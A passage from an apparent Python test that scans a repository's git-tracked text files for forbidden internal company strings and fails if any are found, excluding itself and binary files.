    tracked = subprocess.check_output(["git", "ls-files", "-z"], cwd=str(ROOT)).split(b"\x00")
    offenders: list[str] = []
    for raw in tracked:
        if not raw:
            continue
        rel = raw.decode("utf-8", errors="replace")
        if rel == "tests/test_v031_hardening.py":
            continue
        p = ROOT / rel
        if not p.is_file() or p.suffix.lower() in (".png", ".gif", ".sqlite", ".db", ".duckdb", ".pyc"):
            continue
        txt = p.read_text(encoding="utf-8", errors="ignore")
        for needle in forbidden:
            if needle in txt:
                offenders.append(f"{rel}:{needle}")
    assert not offenders, f"internal corp strings leaked in tracked files: {offenders}"
